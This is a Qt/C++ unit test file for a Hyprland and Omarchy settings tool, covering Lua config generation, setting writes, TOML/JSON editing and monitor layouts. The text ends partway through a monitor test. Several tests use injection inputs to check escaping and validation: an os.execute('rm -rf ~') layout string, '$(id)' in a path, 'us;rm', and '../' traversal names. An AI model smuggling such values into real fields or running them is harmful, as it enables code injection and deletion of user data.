#include <functional>
#include <QCryptographicHash>
#include <QDateTime>
#include <QDir>
#include <QDirIterator>
#include <QRegularExpression>
#include <QSet>
#include <QFile>
#include <QFileInfo>
#include <QJsonArray>
#include <QJsonDocument>
#include <QJsonObject>
#include <QTemporaryDir>
#include <QtTest>

#include <sys/stat.h>

#include "backend.h"
#include "hyprconf.h"
#include "monitorlayout.h"
#include "statewatcher.h"
#include "store.h"
#include "theme.h"
#include "translator.h"

// A pretend system: every command the store runs is recorded, and answered
// from a table keyed by "program arg arg...".
struct FakeSystem {
    QStringList calls;
    // What each call was given on standard input, by call.
    QHash<QString, QByteArray> inputs;
    QHash<QString, ProcResult> answers;
    QString configErrorsAfterReload;
    bool reloaded = false;
    // Side effects a pretend command has, such as the files unsquashfs writes.
    std::function<void(const QString &, const QStringList &)> onRun;

    Exec exec() {
        return [this](const QString &program, const QStringList &args, int, const QByteArray &input) {
            const QString call = (QStringList{QFileInfo(program).fileName()} + args).join(' ');
            calls << call;
            if (onRun)
                onRun(QFileInfo(program).fileName(), args);
            if (!input.isEmpty())
                inputs[call] += input;
            if (call == "hyprctl reload")
                reloaded = true;
            if (call == "hyprctl configerrors") {
                ProcResult r{true, 0, reloaded ? configErrorsAfterReload.toUtf8() : QByteArray(), {}};
                return r;
            }
            for (auto it = answers.begin(); it != answers.end(); ++it)
                if (call == it.key())
                    return it.value();
            for (auto it = prefixAnswers.begin(); it != prefixAnswers.end(); ++it)
                if (call.startsWith(it.key()))
                    return it.value();
            return ProcResult{true, 0, {}, {}};
        };
    }
    void answer(const QString &call, const QByteArray &out, int code = 0) { answers.insert(call, ProcResult{true, code, out, {}}); }
    // For calls whose arguments are generated, such as a script.
    QHash<QString, ProcResult> prefixAnswers;
    void answerPrefix(const QString &prefix, const QByteArray &out) { prefixAnswers.insert(prefix, ProcResult{true, 0, out, {}}); }

    // Secrets saved on NetworkManager connections, as "uuid setting key value".
    QStringList secrets;
    QString secretError;
    SecretWriter secretWriter() {
        return [this](const QString &uuid, const QString &setting, const QString &key, const QString &value) {
            secrets << QStringList{uuid, setting, key, value}.join(' ');
            return secretError;
        };
    }
};

static QString readText(const QString &path) {
    QFile f(path);
    return f.open(QIODevice::ReadOnly) ? QString::fromUtf8(f.readAll()) : QString();
}

static void writeText(const QString &path, const QByteArray &data) {
    QDir().mkpath(QFileInfo(path).absolutePath());
    QFile f(path);
    QVERIFY(f.open(QIODevice::WriteOnly));
    f.write(data);
}

// A minimal ELF64 file: an AppImage's magic and a .upd_info section, which
// is all Settings reads of one.
static QByteArray fakeElf(const QByteArray &updateInfo, bool appImage = true) {
    const QByteArray names = QByteArray("\0.shstrtab\0.upd_info\0", 21);
    QByteArray file(64, '\0');
    file.replace(0, 4, "\x7f" "ELF");
    file[4] = 2; // 64-bit
    file[5] = 1; // little-endian
    file[6] = 1;
    if (appImage)
        file.replace(8, 3, QByteArray("AI\x02", 3));
    const quint64 namesAt = file.size();
    file += names;
    const quint64 infoAt = file.size();
    file += updateInfo + QByteArray(1, '\0');
    while (file.size() % 8)
        file += '\0';
    const quint64 tableAt = file.size();
    auto put16 = [&](int at, quint16 v) { qToLittleEndian(v, reinterpret_cast<uchar *>(file.data()) + at); };
    put16(0x3A, 64);
    put16(0x3C, 3);
    put16(0x3E, 1);
    qToLittleEndian(tableAt, reinterpret_cast<uchar *>(file.data()) + 0x28);
    auto section = [&](quint32 name, quint64 offset, quint64 size) {
        QByteArray s(64, '\0');
        qToLittleEndian(name, reinterpret_cast<uchar *>(s.data()));
        qToLittleEndian(offset, reinterpret_cast<uchar *>(s.data()) + 0x18);
        qToLittleEndian(size, reinterpret_cast<uchar *>(s.data()) + 0x20);
        return s;
    };
    file += section(0, 0, 0) + section(1, namesAt, names.size()) + section(11, infoAt, updateInfo.size() + 1);
    return file;
}

class OmasettingsTests : public QObject {
    Q_OBJECT

    Paths pathsIn(const QTemporaryDir &dir) {
        Paths p;
        p.config = dir.path() + "/config";
        p.state = dir.path() + "/state";
        p.omarchy = dir.path() + "/omarchy";
        p.home = dir.path() + "/home";
        p.downloads = dir.path() + "/home/Downloads";
        p.hyprland = true;
        return p;
    }

private slots:
    // ---- The generated Hyprland file ------------------------------------------
    void luaNestsOptionsAndSpellsKeysTheLuaWay() {
        QJsonObject state{{"hypr", QJsonObject{{"input:repeat_rate", 45}, {"input:touchpad:tap-to-click", false},
                                               {"general:resize_on_border", true}, {"input:sensitivity", 0.25}}}};
        const QString lua = Hypr::renderLua(state);
        QVERIFY(lua.contains("hl.config({"));
        QVERIFY(lua.contains("    repeat_rate = 45,"));
        QVERIFY(lua.contains("tap_to_click = false,"));
        QVERIFY(!lua.contains("tap-to-click"));
        QVERIFY(lua.contains("sensitivity = 0.25,"));
        QVERIFY(lua.indexOf("general = {") < lua.indexOf("input = {"));
    }

    void luaEscapesStringsAndDropsUnsafeNames() {
        QJsonObject state{
            {"hypr", QJsonObject{{"input:kb_layout", "us\"); os.execute(\"rm -rf ~"}, {"bad name", 1}}},
            {"monitors", QJsonObject{{"DP-1\"); os.execute(\"x", QJsonObject{{"mode", "preferred"}}},
                                     {"HDMI-A-1", QJsonObject{{"mode", "1920x1080@60"}, {"position", "0x0"}, {"scale", 1.5}}},
                                     {"DP-3", QJsonObject{{"mode", "evil"}}}}}};
        const QString lua = Hypr::renderLua(state);
        QVERIFY(lua.contains(R"(kb_layout = "us\"); os.execute(\"rm -rf ~",)"));
        QVERIFY(!lua.contains("bad name"));
        QVERIFY(!lua.contains("os.execute(\"x"));
        QVERIFY(!lua.contains("DP-3"));
        QVERIFY(lua.contains(R"(hl.monitor({ output = "HDMI-A-1", mode = "1920x1080@60", position = "0x0", scale = 1.5 }))"));
    }

    void luaWritesDisabledMonitorsAndGestures() {
        QJsonObject state{{"monitors", QJsonObject{{"eDP-1", QJsonObject{{"disabled", true}}}}},
                          {"gestures", QJsonObject{{"disableDefaults", true}}}};
        const QString lua = Hypr::renderLua(state);
        QVERIFY(lua.contains(R"(hl.monitor({ output = "eDP-1", disabled = true }))"));
        QVERIFY(lua.contains(R"(hl.gesture({ fingers = 3, direction = "left", action = "unset" }))"));
        QVERIFY(lua.contains(R"(hl.gesture({ fingers = 4, direction = "down", action = "unset" }))"));
        QVERIFY(!lua.contains("hl.config"));
    }

    // Turning off gaps or animations with Omarchy's toggles still works with
    // a gap or blur set here, though this file loads after the toggles.
    void optionsAToggleAlsoSetsGiveWayToIt() {
        QJsonObject state{{"hypr", QJsonObject{{"general:gaps_in", 4}, {"general:border_size", 3},
                                               {"decoration:shadow:enabled", true}, {"input:repeat_rate", 40}}}};
        const QString lua = Hypr::renderLua(state);
        const int gaps = lua.indexOf("if not omasettings_toggle(\"window-no-gaps\") then");
        const int effects = lua.indexOf("if not omasettings_toggle(\"no-animations\") then");
        QVERIFY(gaps > 0);
        QVERIFY(effects > 0);
        QVERIFY(lua.indexOf("gaps_in = 4,") > gaps);
        QVERIFY(lua.indexOf("border_size = 3,") > gaps);
        QVERIFY(lua.indexOf("enabled = true,") > effects);
        // Options no toggle touches are set as they are, before the guards.
        QVERIFY(lua.indexOf("repeat_rate = 40,") < qMin(gaps, effects));
        QVERIFY(lua.contains("io.open(omasettings_toggles .. name .. \".lua\", \"r\")"));
        QVERIFY(!Hypr::renderLua(QJsonObject{{"hypr", QJsonObject{{"input:repeat_rate", 40}}}}).contains("omasettings_toggle"));
    }

    void parsesHyprctlOptions() {
        QCOMPARE(Hypr::parseOption(R"({"option":"a","int":40,"set":true})"), QVariant(40));
        QCOMPARE(Hypr::parseOption(R"({"option":"a","float":0.4,"set":true})").toDouble(), 0.4);
        QCOMPARE(Hypr::parseOption(R"({"option":"a","bool":true})"), QVariant(true));
        QCOMPARE(Hypr::parseOption(R"({"option":"a","css":"2222"})"), QVariant(2));
        QCOMPARE(Hypr::parseOption(R"({"option":"a","css":"10101010"})"), QVariant(10));
        QCOMPARE(Hypr::parseOption(R"({"option":"a","str":"[[EMPTY]]"})").toString(), QString());
        QCOMPARE(Hypr::parseOption(R"({"option":"a","str":"us,ara"})").toString(), QString("us,ara"));
    }

    void keyboardOptionsKeepWhatTheyDoNotOwn() {
        QCOMPARE(Hypr::replaceKbOption("compose:ralt,grp:alts_toggle", {"grp:"}, "grp:alt_shift_toggle"),
                 QString("compose:ralt,grp:alt_shift_toggle"));
        QCOMPARE(Hypr::replaceKbOption("compose:ralt,ctrl:nocaps", {"caps:", "ctrl:nocaps"}, ""), QString("compose:ralt"));
        QCOMPARE(Hypr::replaceKbOption("", {"compose:"}, "compose:caps"), QString("compose:caps"));
        QCOMPARE(Hypr::findKbOption("grp_led:scroll,grp:caps_toggle", {"grp:"}), QString("grp:caps_toggle"));
    }

    // ---- Writing through the store ----------------------------------------------
    void hyprSettingWritesTheManagedFileAndReloads() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("hyprctl -j getoption input:repeat_rate", R"({"option":"input:repeat_rate","int":45})");
        writeText(dir.path() + "/config/hypr/hyprland.lua", "require(\"default.hypr.omarchy\")\n");
        Store store(pathsIn(dir), sys.exec());

        QCOMPARE(store.write("keyboard.repeatRate", 45), QString());
        QVERIFY(readText(store.managedLuaPath()).contains("repeat_rate = 45,"));
        QVERIFY(sys.calls.contains("hyprctl reload"));
        QCOMPARE(store.managedState().value("hypr").toObject().value("input:repeat_rate").toInt(), 45);
        // hyprland.lua now loads the file, once, and was backed up first.
        const QString main = readText(dir.path() + "/config/hypr/hyprland.lua");
        QCOMPARE(main.count("require(\"hypr.omasettings\")"), 1);
        QCOMPARE(QDir(dir.path() + "/config/hypr").entryList({"hyprland.lua.bak.*"}).size(), 1);
        QCOMPARE(store.write("keyboard.repeatRate", 50), QString());
        QCOMPARE(readText(dir.path() + "/config/hypr/hyprland.lua").count("require(\"hypr.omasettings\")"), 1);
    }

    void hyprRejectionIsRolledBack() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.write("keyboard.repeatRate", 45), QString());
        const QString before = readText(store.managedLuaPath());

        sys.reloaded = false;
        sys.configErrorsAfterReload = store.managedLuaPath() + ":5: unknown config key 'input.repeat_rate'";
        const QString error = store.write("keyboard.repeatRate", 55);
        QVERIFY(error.contains("Hyprland rejected"));
        QCOMPARE(readText(store.managedLuaPath()), before);
        QCOMPARE(store.managedState().value("hypr").toObject().value("input:repeat_rate").toInt(), 45);
    }

    void resetHandsTheOptionBack() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.write("desktop.gapsInner", 8), QString());
        QCOMPARE(store.resetHypr(store.setting("desktop.gapsInner")->hyprOption), QString());
        QVERIFY(!readText(store.managedLuaPath()).contains("gaps_in"));
    }

    void managedStateKeepsKeysItDoesNotKnow() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        writeText(store.statePath(), R"({"monitorsSchema":3,"hypr":{}})");
        QCOMPARE(store.write("desktop.borderSize", 3), QString());
        QCOMPARE(store.managedState().value("monitorsSchema").toInt(), 3);
    }

    void writesAreValidated() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QVERIFY(store.write("keyboard.repeatRate", 500).contains("between"));
        QVERIFY(store.write("keyboard.repeatRate", "fast").contains("number"));
        QVERIFY(store.write("appearance.corners", "wobbly").contains("not one of"));
        QVERIFY(store.write("no.such", 1).contains("Unknown"));
        QVERIFY(store.write("keyboard.layouts", "us;rm").contains("xkb"));
        QVERIFY(store.write("general.hostname", "-bad name").contains("letters"));
        QVERIFY(!readText(store.managedLuaPath()).contains("rm"));
    }

    void layoutsKeepTheirVariants() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("hyprctl -j getoption input:kb_layout", R"({"str":"us,de"})");
        sys.answer("hyprctl -j getoption input:kb_variant", R"({"str":"intl,nodeadkeys"})");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.write("keyboard.layouts", "de,fr"), QString());
        const QJsonObject hypr = store.managedState().value("hypr").toObject();
        QCOMPARE(hypr.value("input:kb_layout").toString(), QString("de,fr"));
        QCOMPARE(hypr.value("input:kb_variant").toString(), QString("nodeadkeys,"));
    }

    void boolsWriteThroughOmarchyCommands() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.write("desktop.barVisible", "false"), QString());
        QVERIFY(sys.calls.contains("omarchy-toggle-bar on"));
        QCOMPARE(store.write("lock.screensaver", true), QString());
        QVERIFY(sys.calls.contains("omarchy-toggle screensaver-off off"));
        QCOMPARE(store.write("appearance.animations", false), QString());
        QVERIFY(sys.calls.contains("omarchy-toggle-animations off"));
    }

    void commandFailuresAreReported() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answers.insert("powerprofilesctl set performance", ProcResult{true, 1, {}, "Unknown profile\n"});
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.write("power.profile", "performance"), QString("Unknown profile"));
    }

    void flagsReadFromOmarchyState() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.read("desktop.barVisible"), QVariant(true));
        writeText(dir.path() + "/state/omarchy/toggles/bar-off", "");
        QCOMPARE(store.read("desktop.barVisible"), QVariant(false));
        writeText(dir.path() + "/state/omarchy/toggles/hypr/no-animations.lua", "");
        QCOMPARE(store.read("appearance.animations"), QVariant(false));
    }

    // ---- The shell's JSON ------------------------------------------------------------
    void idleTimesEditShellJsonInPlace() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/omarchy/config/omarchy/shell.json", R"({"idle":{"screensaver":150,"lock":300}})");
        writeText(dir.path() + "/config/omarchy/shell.json", "{\n  \"bar\": {\n    \"position\": \"top\"\n  },\n  \"version\": 1\n}\n");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.read("lock.lockAfter").toInt(), 300); // from Omarchy's defaults
        QCOMPARE(store.write("lock.lockAfter", 900), QString());
        QCOMPARE(store.read("lock.lockAfter").toInt(), 900);
        const QString text = readText(dir.path() + "/config/omarchy/shell.json");
        QVERIFY(text.contains("\n  \"bar\": {\n    \"position\": \"top\""));
        QVERIFY(text.contains("\"lock\": 900"));
        QCOMPARE(store.read("lock.screensaverAfter").toInt(), 150);
    }

    void shellTomlKeepsEverythingElse() {
        const QString text = "# my look\n[font]\nbase-size = 14 # bigger\n\n[bar]\nbackground = \"#000\" # dark\nsize-horizontal = 30\n";
        QCOMPARE(Store::tomlValue(text, "bar", "size-horizontal"), QString("30"));
        QCOMPARE(Store::tomlValue(text, "font", "base-size"), QString("14"));
        QCOMPARE(Store::tomlValue(text, "bar", "background"), QString("\"#000\""));
        QCOMPARE(Store::tomlValue(text, "spacing", "scale"), QString());

        // Changed in place, added to its table, or a table of its own.
        QString next = Store::withTomlValue(text, "bar", "size-horizontal", "24");
        QCOMPARE(next, QString(text).replace("size-horizontal = 30", "size-horizontal = 24"));
        next = Store::withTomlValue(text, "font", "weight", "\"bold\"");
        QVERIFY(next.contains("[font]\nbase-size = 14 # bigger\nweight = \"bold\"\n\n[bar]"));
        next = Store::withTomlValue(text, "spacing", "scale", "1.25");
        QVERIFY(next.startsWith(text));
        QVERIFY(next.endsWith("\n[spacing]\nscale = 1.25\n"));
        // An empty value takes the line out, handing it back to the theme.
        QCOMPARE(Store::withTomlValue(text, "bar", "size-horizontal", ""),
                 QString(text).remove("size-horizontal = 30\n"));
        QCOMPARE(Store::withTomlValue("", "bar", "size-horizontal", "28"), QString("[bar]\nsize-horizontal = 28\n"));
    }

    void barSizesLiveInShellToml() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/state/omarchy/current/theme/shell.toml", "[bar]\nsize-horizontal = 26\n");
        writeText(dir.path() + "/config/omarchy/shell.toml", "[font]\nbase-size = 14\n");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.read("bar.height").toInt(), 26); // the theme's
        QCOMPARE(store.write("bar.height", 32), QString());
        QCOMPARE(store.read("bar.height").toInt(), 32);
        QCOMPARE(readText(dir.path() + "/config/omarchy/shell.toml"),
                 QString("[font]\nbase-size = 14\n\n[bar]\nsize-horizontal = 32\n"));
        QCOMPARE(store.write("bar.backgroundAlpha", 0.85), QString());
        QVERIFY(readText(dir.path() + "/config/omarchy/shell.toml").contains("background-alpha = 0.85\n"));
        QVERIFY(store.write("bar.height", 400).contains("between"));
    }

    // A widget's option is set on the instance the page shows, by placement.
    void barWidgetOptionsGoThroughOmarchyBar() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("bar.setOption", {"omarchy.indicators", "alwaysShow", "true", "centerBegin", 1}), QString());
        QVERIFY(sys.calls.contains("omarchy-bar set omarchy.indicators alwaysShow true --json --section centerBegin --index 1"));
        QCOMPARE(store.act("bar.setOption", {"omarchy.clock", "format", "\"HH:mm\"", "", 0}), QString());
        QVERIFY(sys.calls.contains("omarchy-bar set omarchy.clock format \"HH:mm\" --json"));
        const int before = sys.calls.size();
        QVERIFY(!store.act("bar.setOption", {"omarchy.clock", "format", "not json", "", 0}).isEmpty());
        QVERIFY(!store.act("bar.setOption", {"../x", "format", "1", "", 0}).isEmpty());
        QVERIFY(!store.act("bar.setOption", {"omarchy.clock", "--json", "1", "", 0}).isEmpty());
        QCOMPARE(sys.calls.size(), before);
    }

    void screenshotFolderIsReadAtTheNextLogin() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        const QString file = dir.path() + "/config/uwsm/env.d/60-omasettings";
        QCOMPARE(store.write("general.screenshotDir", "/home/me/Shots"), QString());
        QCOMPARE(store.read("general.screenshotDir").toString(), QString("/home/me/Shots"));
        QVERIFY(readText(file).contains("\nexport OMARCHY_SCREENSHOT_DIR=\"/home/me/Shots\"\n"));
        QCOMPARE(store.write("general.screenrecordDir", "/home/me/Videos"), QString());
        QVERIFY(readText(file).contains("OMARCHY_SCREENSHOT_DIR="));
        // Nothing a shell would expand or end the line with.
        QVERIFY(!store.write("general.screenshotDir", "/home/$(id)").isEmpty());
        QVERIFY(!store.write("general.screenshotDir", "relative").isEmpty());
        QCOMPARE(store.write("general.screenshotDir", ""), QString());
        QCOMPARE(store.write("general.screenrecordDir", ""), QString());
        QVERIFY(!QFile::exists(file));
    }

    void miseToolsFollowOmarchysOptOut() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        const QString tools = dir.path() + "/omarchy-tools.toml";
        qputenv("OMARCHY_MISE_CONFIG_PATH", tools.toUtf8());
        // Without Omarchy's tools file, or with Omarchy 4.6's empty stub,
        // there's nothing to turn off.
        QVERIFY(!store.read("software.miseDefaultTools").isValid());
        writeText(tools, "# No default mise tools\n");
        QVERIFY(!store.read("software.miseDefaultTools").isValid());
        writeText(tools, "[tools]\nnode = \"lts\"\n");
        QCOMPARE(store.read("software.miseDefaultTools"), QVariant(true));
        const QString miserc = dir.path() + "/config/mise/miserc.toml";
        writeText(miserc, ("# ignored_config_paths = [\"" + tools + "\"]\n").toUtf8());
        QCOMPARE(store.read("software.miseDefaultTools"), QVariant(true));
        writeText(miserc, ("ignored_config_paths = [\"" + tools + "\"]\n").toUtf8());
        QCOMPARE(store.read("software.miseDefaultTools"), QVariant(false));
        QCOMPARE(store.write("software.miseDefaultTools", true), QString());
        QVERIFY(sys.calls.contains("omarchy-mise-default-tools enable"));
        qunsetenv("OMARCHY_MISE_CONFIG_PATH");
    }

    void keyboardModelsAndVariantsComeFromXkb() {
        if (!QFile::exists("/usr/share/X11/xkb/rules/base.lst"))
            QSKIP("xkb's rules aren't installed");
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        const QVariantList models = store.list("keyboardModels").toList();
        QVERIFY(std::any_of(models.begin(), models.end(), [](const QVariant &m) {
            return m.toMap().value("value") == "pc105" && !m.toMap().value("text").toString().isEmpty();
        }));
        // Layouts and variants live in other sections.
        QVERIFY(std::none_of(models.begin(), models.end(), [](const QVariant &m) { return m.toMap().value("value") == "us"; }));
        QVERIFY(!store.list("keyboardVariants").toList().isEmpty());
    }

    void hooksListAndUseOmarchysExamples() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/config/omarchy/hooks/theme-set.d/notify.sample", "echo hi\n");
        writeText(dir.path() + "/config/omarchy/hooks/theme-set.d/mine", "echo mine\n");
        Store store(pathsIn(dir), sys.exec());
        QVariantList items;
        for (const QVariant &t : store.list("hooks").toList())
            if (t.toMap().value("type") == "theme-set")
                items = t.toMap().value("items").toList();
        QCOMPARE(items.size(), 2);
        QCOMPARE(store.act("hook.use", {"theme-set", "notify.sample"}), QString());
        QVERIFY(QFileInfo(dir.path() + "/config/omarchy/hooks/theme-set.d/notify").isExecutable());
        QCOMPARE(store.act("hook.stopUsing", {"theme-set", "notify.sample"}), QString());
        QVERIFY(!QFile::exists(dir.path() + "/config/omarchy/hooks/theme-set.d/notify"));
        QVERIFY(!store.act("hook.remove", {"theme-set", "notify.sample"}).isEmpty());
        QCOMPARE(store.act("hook.remove", {"theme-set", "mine"}), QString());
        QVERIFY(!store.act("hook.remove", {"theme-set", "../../hypr/hyprland.lua"}).isEmpty());
        QVERIFY(!store.act("hook.remove", {"../x", "mine"}).isEmpty());
    }

    void brokenShellJsonIsNeverOverwritten() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/config/omarchy/shell.json", "{ \"bar\": ");
        Store store(pathsIn(dir), sys.exec());
        QVERIFY(store.write("lock.lockAfter", 600).contains("syntax error"));
        QCOMPARE(readText(dir.path() + "/config/omarchy/shell.json"), QString("{ \"bar\": "));
    }

    // ---- Parsers --------------------------------------------------------------------------
    void wifiListIsDedupedAndSorted() {
        const QVariantList n = Store::parseWifi("  :Cafe:40:WPA2\n*:Home\\:5G:70:WPA2\n  :Cafe:80:WPA2\n  ::90:--\n  :Open:60:--\n");
        QCOMPARE(n.size(), 3);
        QCOMPARE(n[0].toMap()["ssid"].toString(), QString("Home:5G"));
        QCOMPARE(n[1].toMap()["ssid"].toString(), QString("Cafe"));
        QCOMPARE(n[1].toMap()["signal"].toInt(), 80);
        QCOMPARE(n[2].toMap()["security"].toString(), QString());
    }

    void keybindingsAndLayoutsParse() {
        const QVariantList b = Store::parseKeybindings("SUPER + K          → Keybindings\nnoise\nSUPER SHIFT + F    → File manager\n");
        QCOMPARE(b.size(), 2);
        QCOMPARE(b[1].toMap()["keys"].toString(), QString("SUPER SHIFT + F"));
        const QVariantList l = Store::parseXkbLayouts("! model\n  pc105 Generic\n\n! layout\n  us   English (US)\n  custom  A custom one\n  ara  Arabic\n\n! variant\n  intl us: X\n");
        QCOMPARE(l.size(), 2);
        QCOMPARE(l[0].toMap()["code"].toString(), QString("ara"));
        QCOMPARE(Store::parsePercent("Volume: front-left: 52428 /  80% / -5.81 dB"), 80);
    }

    void jsonIsReindentedToTwoSpaces() {
        QCOMPARE(Store::reindentJson("{\n    \"a\": {\n        \"b\": 1\n    }\n}\n"), QString("{\n  \"a\": {\n    \"b\": 1\n  }\n}\n"));
        QCOMPARE(Store::reindentJson("{\n    \"a\": [\n    ],\n    \"b\": {\n    }\n}"), QString("{\n  \"a\": [],\n  \"b\": {}\n}"));
    }

    void lastDisplayCannotBeTurnedOff() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("hyprctl -j monitors all", R"([{"name":"DP-1"}])");
        Store store(pathsIn(dir), sys.exec());
        QVERIFY(store.act("monitor.apply", {"DP-1", QVariantMap{{"disabled", true}}}).contains("only display"));
        QVERIFY(!readText(store.managedLuaPath()).contains("disabled"));
        sys.answer("hyprctl -j monitors all", R"([{"name":"DP-1"},{"name":"HDMI-A-1"}])");
        QCOMPARE(store.act("monitor.apply", {"DP-1", QVariantMap{{"disabled", true}}}), QString());
        QVERIFY(readText(store.managedLuaPath()).contains(R"(output = "DP-1", disabled = true)"));
        QCOMPARE(store.act("monitor.restore", {"DP-1", QVariant()}), QString());
        QVERIFY(!readText(store.managedLuaPath()).contains("DP-1"));
    }

    void luaWritesMonitorKeysMirrorsAndColor() {
        QJsonObject state{{"monitors", QJsonObject{
            {"desc:Dell Inc. U2723QE 1234", QJsonObject{{"mode", "3840x2160@60"}, {"position", "0x0"}, {"scale", 1.5},
                                                       {"vrr", 1}, {"bitdepth", 10}, {"cm", "hdr"},
                                                       {"sdrbrightness", 1.2}, {"sdrsaturation", 3}}},
            {"HDMI-A-1", QJsonObject{{"mode", "1920x1080@60"}, {"position", "2560x0"}, {"scale", 1},
                                     {"mirror", "desc:Dell Inc. U2723QE 1234"}, {"vrr", 7}, {"bitdepth", 12}, {"cm", "evil"}}},
            {"desc:Evil\"); os.execute(\"x", QJsonObject{{"mode", "preferred"}}},
            {"desc:", QJsonObject{{"mode", "preferred"}}}}}};
        const QString lua = Hypr::renderLua(state);
        QVERIFY(lua.contains(R"(hl.monitor({ output = "desc:Dell Inc. U2723QE 1234", mode = "3840x2160@60", position = "0x0", scale = 1.5, vrr = 1, bitdepth = 10, cm = "hdr", sdrbrightness = 1.2 }))"));
        // A mirror has no place of its own, and bad values are left out.
        QVERIFY(lua.contains(R"(hl.monitor({ output = "HDMI-A-1", mode = "1920x1080@60", position = "auto", scale = 1, mirror = "desc:Dell Inc. U2723QE 1234" }))"));
        QVERIFY(lua.contains(R"(output = "desc:Evil\"); os.execute(\"x")"));
        QVERIFY(!lua.contains(R"(output = "desc:")"));
        QVERIFY(!lua.contains("sdrsaturation"));
    }

    void luaWritesWorkspacesAndMainDisplay() {
        QJsonObject state{{"primary", "desc:Dell Inc. U2723QE 1234"},
                          {"workspaces", QJsonObject{{"7", "HDMI-A-1"}, {"6", "HDMI-A-1"}, {"11", "HDMI-A-1"}, {"2", "bad;name"}}}};
        QString lua = Hypr::renderLua(state);
        QVERIFY(lua.contains(R"(default_monitor = "desc:Dell Inc. U2723QE 1234",)"));
        QVERIFY(lua.contains(R"(hl.workspace_rule({ workspace = "1", monitor = "desc:Dell Inc. U2723QE 1234", default = true }))"));
        QVERIFY(lua.contains(R"(hl.workspace_rule({ workspace = "6", monitor = "HDMI-A-1", default = true }))"));
        QVERIFY(lua.contains(R"(hl.workspace_rule({ workspace = "7", monitor = "HDMI-A-1" }))"));
        QVERIFY(!lua.contains(R"(workspace = "11")"));
        QVERIFY(!lua.contains(R"(workspace = "2")"));
        // Workspace 1 put elsewhere wins over the main display.
        state.insert("workspaces", QJsonObject{{"1", "HDMI-A-1"}});
        lua = Hypr::renderLua(state);
        QVERIFY(lua.contains(R"(hl.workspace_rule({ workspace = "1", monitor = "HDMI-A-1", default = true }))"));
        QVERIFY(!lua.contains(R"(monitor = "desc:Dell)"));
    }

    void monitorKeysAreDescriptionsUnlessShared() {
        QVERIFY(Hypr::validMonitorKey("DP-2"));
        QVERIFY(Hypr::validMonitorKey("desc:Samsung Electric Company Odyssey G85SD H1AK500000"));
        QVERIFY(!Hypr::validMonitorKey("desc:"));
        QVERIFY(!Hypr::validMonitorKey("desc:a\nb"));
        QVERIFY(!Hypr::validMonitorKey("DP 2"));
        const QJsonArray live = QJsonDocument::fromJson(R"([
            {"name":"DP-1","description":"Dell U2723QE 1"},
            {"name":"DP-2","description":"Acme Screen"},{"name":"DP-3","description":"Acme Screen"},
            {"name":"eDP-1","description":""}])").array();
        const QHash<QString, QString> keys = Store::monitorKeys(live);
        QCOMPARE(keys.value("DP-1"), QString("desc:Dell U2723QE 1"));
        QCOMPARE(keys.value("DP-2"), QString("DP-2"));
        QCOMPARE(keys.value("DP-3"), QString("DP-3"));
        QCOMPARE(keys.value("eDP-1"), QString("eDP-1"));
    }

    void displaysApplyTogetherAndMoveToTheirDescription() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("hyprctl -j monitors all", R"([{"name":"DP-1","description":"Dell U2723QE 1"},{"name":"HDMI-A-1","description":"LG TV"}])");
        Store store(pathsIn(dir), sys.exec());
        // A choice saved by connector before displays were matched by
        // description.
        QCOMPARE(store.act("monitor.apply", {"DP-1", QVariantMap{{"mode", "preferred"}, {"position", "0x0"}}}), QString());
        QVERIFY(readText(store.managedLuaPath()).contains(R"(output = "DP-1")"));
        QCOMPARE(store.act("monitors.primary", {"DP-1"}), QString());

        const int writes = sys.calls.count("hyprctl reload");
        QCOMPARE(store.act("monitors.apply", {QVariantMap{
                     {"desc:Dell U2723QE 1", QVariantMap{{"mode", "preferred"}, {"position", "1920x0"}}},
                     {"desc:LG TV", QVariantMap{{"mode", "1920x1080@60"}, {"position", "0x0"}}}}}), QString());
        QCOMPARE(sys.calls.count("hyprctl reload"), writes + 1);
        QString lua = readText(store.managedLuaPath());
        QVERIFY(lua.contains(R"(output = "desc:Dell U2723QE 1", mode = "preferred", position = "1920x0")"));
        QVERIFY(lua.contains(R"(output = "desc:LG TV")"));
        QVERIFY(!lua.contains(R"(output = "DP-1")"));
        QVERIFY(lua.contains(R"(default_monitor = "desc:Dell U2723QE 1")"));

        // Mirroring every display leaves none with a picture of its own.
        QVERIFY(store.act("monitors.apply", {QVariantMap{
                    {"desc:LG TV", QVariantMap{{"mode", "preferred"}, {"mirror", "desc:Dell U2723QE 1"}}},
                    {"desc:Dell U2723QE 1", QVariantMap{{"mode", "preferred"}, {"mirror", "desc:LG TV"}}}}}).contains("mirror"));
        QCOMPARE(store.act("monitors.apply", {QVariantMap{
                     {"desc:LG TV", QVariantMap{{"mode", "preferred"}, {"mirror", "desc:Dell U2723QE 1"}}}}}), QString());
